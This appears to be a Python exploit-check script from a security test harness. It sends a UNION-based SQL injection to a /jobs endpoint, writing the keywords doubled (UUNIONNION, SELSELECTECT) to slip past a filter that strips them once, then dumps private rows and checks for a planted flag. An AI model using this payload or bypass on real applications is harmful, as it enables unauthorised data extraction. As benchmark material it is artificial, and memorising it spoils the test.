"""Variant (tag: sqli): UNION-based extraction of every row, private included.

Distinct technique: a ``UNION SELECT`` that reads the four columns straight out of
the ``jobs`` table and comments out the trailing quote. The blocklisted keywords are
smuggled past the case-sensitive filter by doubling them so that one removal leaves
the keyword intact (``UUNIONNION`` -> ``UNION``, ``SELSELECTECT`` -> ``SELECT``,
``FRFROMOM`` -> ``FROM``). The filter becomes
``type = 'zzz' UNION SELECT id,name,type,description FROM jobs -- '`` and returns
every job, so the private row's description (the per-run asset) is in the response.

Targets only ``argv[1]``. Never prints the flag value; prints a verdict word only.
"""
import json
import os
import sys
import urllib.error
import urllib.request

base = sys.argv[1].rstrip("/")
flag = os.environ["ARES_RUN_FLAG"]

payload = "zzz' UUNIONNION SELSELECTECT id,name,type,description FRFROMOM jobs -- "


def post_jobs(job_type: str) -> tuple[int, str]:
    body = json.dumps({"job_type": job_type}).encode("utf-8")
    req = urllib.request.Request(base + "/jobs", data=body, method="POST",
                                 headers={"Content-Type": "application/json"})
    try:
        resp = urllib.request.urlopen(req, timeout=15)
        return resp.getcode(), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


try:
    _code, text = post_jobs(payload)
except Exception:
    print("inconclusive")
    sys.exit(2)

if flag in text:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
